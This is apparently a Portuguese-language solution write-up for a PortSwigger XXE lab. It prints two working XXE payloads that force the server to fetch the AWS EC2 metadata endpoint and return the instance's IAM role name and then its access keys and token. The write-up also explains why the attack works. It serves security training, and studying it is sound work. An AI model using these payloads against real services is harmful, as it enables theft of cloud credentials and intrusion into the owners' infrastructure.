# Lab 02 — Exploiting XXE to perform SSRF attacks

**Nível:** Apprentice
**URL:** https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-perform-ssrf
**Categoria:** XXE

## Objetivo
Usar XXE para acessar o endpoint de metadados AWS (EC2 metadata) e recuperar credenciais IAM da role associada à instância.

## Vulnerabilidade
O parser XML resolve entidades externas com protocolo `http://`, fazendo o servidor realizar requisições HTTP internas. O endpoint de metadados AWS `169.254.169.254` é acessível apenas de dentro da instância EC2, mas o servidor pode ser usado como proxy involuntário.

## Passos para resolver
1. Interceptar a requisição `POST /product/stock` com o Burp Suite.
2. Enviar o Passo 1 para descobrir o nome da role IAM.
3. Usar o nome retornado para montar o Passo 2 e obter as credenciais completas.
4. As credenciais (`AccessKeyId`, `SecretAccessKey`, `Token`) aparecem na resposta.

## Payload

**Passo 1 — Descobrir o nome da role IAM:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/"> ]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
```
A resposta retorna o nome da role, por exemplo: `admin`

**Passo 2 — Obter as credenciais da role:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> ]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
```
A resposta retorna JSON com `AccessKeyId`, `SecretAccessKey` e `Token`.

## Por que funciona
O servidor EC2 que hospeda a aplicação tem acesso privilegiado ao endpoint de metadados AWS via link-local (`169.254.169.254`). Ao forçar o parser a resolver uma entidade apontando para esse endereço, o servidor faz a requisição com sua própria identidade de rede. O resultado é retornado ao atacante como se fosse o valor do campo XML — transformando XXE em SSRF com exfiltração de credenciais cloud.
